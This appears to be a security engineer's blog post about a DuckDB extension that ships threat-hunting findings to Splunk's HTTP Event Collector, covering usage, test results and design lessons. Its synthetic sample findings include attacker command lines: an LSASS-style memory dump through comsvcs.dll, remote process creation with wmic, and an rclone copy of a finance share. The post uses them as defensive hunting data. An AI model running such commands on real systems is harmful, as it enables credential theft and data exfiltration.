# From DuckDB to Splunk in One COPY: Writing a DuckDB Extension for the HTTP Event Collector

At the Blue Team Village (307c) we gave a talk on threat hunting with DuckDB:
raw logs to Parquet, `LIKE` against full-text search, LLM calls inside SQL,
CloudTrail read straight from S3. The last step of every demo was the same.
The hunt ran locally, and only the findings went to Splunk, where the rest of
the team already works.

That last step was the weakest part of the talk. It was a SQL macro that
turned a table into HEC events, a `COPY` to a JSON file, and a shell script
that cut the file into batches and posted them with `curl`. It worked, but it
took three tools to do one thing, and it needed a different script on
Windows.

So I wrote the step as a DuckDB extension. This note is about what it does,
and about the four things I only learned by running it against a real
Splunk.

## What it looks like

```sql
LOAD splunk_hec;

CREATE SECRET hec (
    TYPE splunk_hec,
    TOKEN '00000000-0000-0000-0000-000000000000',
    SCOPE 'https://splunk.example.com:8088'
);

COPY findings TO 'https://splunk.example.com:8088'
    (FORMAT splunk_hec, INDEX 'threat_hunting', SOURCETYPE 'duckdb:hunting', HOST_COLUMN 'host');
```

Each row becomes one event for the
[HTTP Event Collector](https://docs.splunk.com/Documentation/Splunk/latest/Data/UsetheHTTPEventCollector).
The row goes inside `event`, the time comes from a timestamp column, and the
rows are sent in batches from several threads. `COPY` is the natural verb
here: DuckDB already uses it to write Parquet, CSV and JSON, and an extension
can register its own format for it.

The token lives in a DuckDB secret, matched by the URL. It is never part of
the query, so it does not end up in the shell history, in a query log or in
a screenshot of the terminal. `duckdb_secrets()` shows it as `redacted`.

## A small investigation, end to end

Four findings from a synthetic intrusion: a credential dump through
`comsvcs.dll`, lateral movement with WMI, the command that arrived on the
file server, and an `rclone` copy of a share.

```sql
CREATE TABLE findings AS
SELECT * FROM (VALUES
  (TIMESTAMP '2026-12-05 10:02:11', 'WS-014', 'H1 credential access', 'rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 712 C:\Temp\d.bin full', 'T1003.001'),
  (TIMESTAMP '2026-12-05 10:04:37', 'WS-014', 'H2 lateral movement', 'wmic /node:SRV-FS01 process call create "cmd /c whoami"', 'T1047'),
  (TIMESTAMP '2026-12-05 10:09:58', 'SRV-FS01', 'H2 lateral movement', 'cmd.exe /c whoami', 'T1047'),
  (TIMESTAMP '2026-12-05 10:15:20', 'SRV-FS01', 'H3 exfiltration', 'rclone.exe copy D:\Shares\Finance remote:backup', 'T1567.002')
) AS t(ts, host, hypothesis, command_line, technique);
```

Before sending anything, I want to see what Splunk will receive. Any target
that is not a URL gets the same events written to a file, one per line:

```sql
COPY findings TO 'findings_hec.json'
    (FORMAT splunk_hec, INDEX 'threat_hunting', SOURCETYPE 'duckdb:hunting', HOST_COLUMN 'host');
```

The first line of that file:

```json
{"time":1796464931.000000,"host":"WS-014","source":"duckdb","sourcetype":"duckdb:hunting","index":"threat_hunting","event":{"ts":"2026-12-05 10:02:11","hypothesis":"H1 credential access","command_line":"rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 712 C:\\Temp\\d.bin full","technique":"T1003.001"}}
```

The file also covers networks where the analysis machine cannot reach
Splunk: it can be carried elsewhere and sent with
`curl --data-binary @findings_hec.json`.

Then the real send, with an investigation id so the events can be found as a
group:

```sql
COPY (SELECT *, 'INC-2026-002' AS investigation FROM findings)
  TO 'https://splunk.example.com:8088'
  (FORMAT splunk_hec, INDEX 'threat_hunting', SOURCETYPE 'duckdb:hunting', HOST_COLUMN 'host');
```

And on the Splunk side, from the search API of the test instance:

```
index=threat_hunting sourcetype="duckdb:hunting" investigation="INC-2026-002"
| sort _time | eval time=strftime(_time, "%Y-%m-%d %H:%M:%S")
| table time host hypothesis technique
```

```
time,host,hypothesis,technique
"2026-12-05 10:02:11","WS-014","H1 credential access","T1003.001"
"2026-12-05 10:04:37","WS-014","H2 lateral movement",T1047
"2026-12-05 10:09:58","SRV-FS01","H2 lateral movement",T1047
"2026-12-05 10:15:20","SRV-FS01","H3 exfiltration","T1567.002"
```

`_time` is the time of the finding, not the time it was sent, so the events
fall in the right place on the timeline next to the original telemetry. The
fields are extracted at search time because the event is JSON.

## Four things a real Splunk taught me

The SQL tests passed on the first complete build. Every one of the problems
below showed up only when the extension talked to a real Splunk (a Splunk
10.6 container) or ran in the official build pipeline.

**1. A column name can collide with Splunk's own fields.** My first version
put the whole row inside `event`, including the `host` column that was also
used as the event host. Splunk extracted `host` again from the JSON, and the
search above came back with `WS-014` twice in every row: a multivalued host.
The column named in `HOST_COLUMN` is now used only for the event host and
left out of the body. Nothing is lost, because its value is the host.

**2. Some option names are already taken.** I called the batch option
`BATCH_SIZE`. The tests showed that `BATCH_SIZE 0` was accepted without an
error, which made no sense until I read DuckDB's binder: `BATCH_SIZE` is a
reserved `COPY` option, an alias of `ROW_GROUP_SIZE` for Parquet. DuckDB
consumed it before the extension ever saw it. The option is now
`EVENTS_PER_REQUEST`.

**3. The certificate must be checked, whatever the HTTP client does.** The
requests go through DuckDB's HTTP layer, from the `httpfs` extension, so
proxies, timeouts and `ca_cert_file` follow the user's settings and the
extension has no TLS code of its own. But `httpfs` has two HTTP clients, and
one of them does not verify certificates unless told to. For a request that
carries a credential, that is not acceptable, so the extension asks DuckDB to
require verification on every request. The end-to-end test checks that a
self-signed certificate is refused. In a lab with a self-signed certificate,
the check is turned off for that one URL with DuckDB's own `http` secret,
`CREATE SECRET (TYPE http, VERIFY_SSL false, SCOPE '...')`, or better, kept on
with `SET ca_cert_file`.

My first attempt at that opt-out set the TLS flags on the request parameters
after `httpfs` had built them. It failed with "HTTP transport parameters
changed after their reuse domain was captured": `httpfs` groups connections
by their TLS settings to reuse them, and changing the settings afterwards
would mix the groups. Using the public call that requires verification, and
leaving the opt-out to the standard `http` secret, keeps the extension inside
the rules of that cache.

**4. Not every error can be retried.** A `POST` to the HEC is not
idempotent: if the connection drops after Splunk indexed the batch, sending
it again duplicates the events. So the extension retries only when Splunk
says, in its answer, that it did not take the batch: HTTP 429 and 503 ("server
is busy"). Any other error stops the `COPY` with Splunk's own message and the
number of events already accepted:

```
IO Error: Splunk HEC at https://splunk.example.com:8088/services/collector/event did not accept a batch of 1 events (HTTP 403: {"text":"Invalid token","code":4}). Events accepted before the failure: 0
```

## How it was tested

The extension is built with DuckDB's
[extension template](https://github.com/duckdb/extension-template) for
version 2.0.1. Two kinds of tests run on it:

- **SQL tests**, run by `make test` and by the CI on every push: the events
  written to a file, every option, escaping of quotes, backslashes, control
  characters and accents, `NaN` and infinity written as `null`, values of the
  `JSON` type embedded as they are, nested `STRUCT`, `LIST` and `MAP`, the
  errors, and the token redacted in `duckdb_secrets()`.
- **An end-to-end test** (`test/hec/run_e2e.sh`) against a real Splunk. It
  sends 2,500 rows from 4 threads in batches of 100 and then asks Splunk's
  search API what arrived:

```
ok   COPY of 2500 rows finished without errors
ok   Splunk has 2500 events, no loss and no duplicates
ok   fields extracted (hipotese=H1: 834)
ok   host taken from HOST_COLUMN (WS-3: 500)
ok   _time comes from ts (2026-12-05 10:00:42 UTC)
ok   wrong token: HTTP 403: {"text":"Invalid token","code":4}). Events accepted before the failure: 0
ok   self-signed certificate refused with VERIFY_SSL on
all end-to-end checks passed (run_id=e2e-1797939777)
```

## Limits

- **Partial failures leave events behind.** Batches already accepted stay in
  Splunk, and because batches run in parallel they are not always the first
  rows of the query. An investigation id column makes them easy to find and
  delete before sending again.
- **No indexer acknowledgment.** A `CHANNEL` in the secret is sent as the
  `X-Splunk-Request-Channel` header that tokens with acknowledgment ask for,
  but the extension does not poll `/services/collector/ack` to confirm the
  events were indexed. I have not tested it against such a token.
- **It sends events, not metrics.** The `/services/collector/raw` endpoint
  and metric events are not covered.

## Getting it

The source, the tests and the full option list are on GitHub:
[debugactiveprocess/duckdb-splunk-extension](https://github.com/debugactiveprocess/duckdb-splunk-extension).
The extension has been submitted to the
[DuckDB community extensions](https://duckdb.org/community_extensions/)
repository. Once it is listed, installing it is one line:

```sql
INSTALL splunk_hec FROM community;
```

## References

- **Splunk HTTP Event Collector**: [https://docs.splunk.com/Documentation/Splunk/latest/Data/UsetheHTTPEventCollector](https://docs.splunk.com/Documentation/Splunk/latest/Data/UsetheHTTPEventCollector)
- **DuckDB extension template**: [https://github.com/duckdb/extension-template](https://github.com/duckdb/extension-template)
- **DuckDB community extensions**: [https://duckdb.org/community_extensions/](https://duckdb.org/community_extensions/)
- **DuckDB secrets manager**: [https://duckdb.org/docs/stable/configuration/secrets_manager](https://duckdb.org/docs/stable/configuration/secrets_manager)
- **The talk: Threat Hunting com DuckDB**: [https://github.com/debugactiveprocess/threat-hunting-duckdb](https://github.com/debugactiveprocess/threat-hunting-duckdb)
- **Previous note: Using DuckDB for CTI and DFIR Investigations**: [Using-DuckDB-for-CTI-and-DFIR-Investigations.md](Using-DuckDB-for-CTI-and-DFIR-Investigations.md)

*(The findings in this note are synthetic, made for the example. The Splunk
output comes from a local Splunk 10.6 test instance.)*
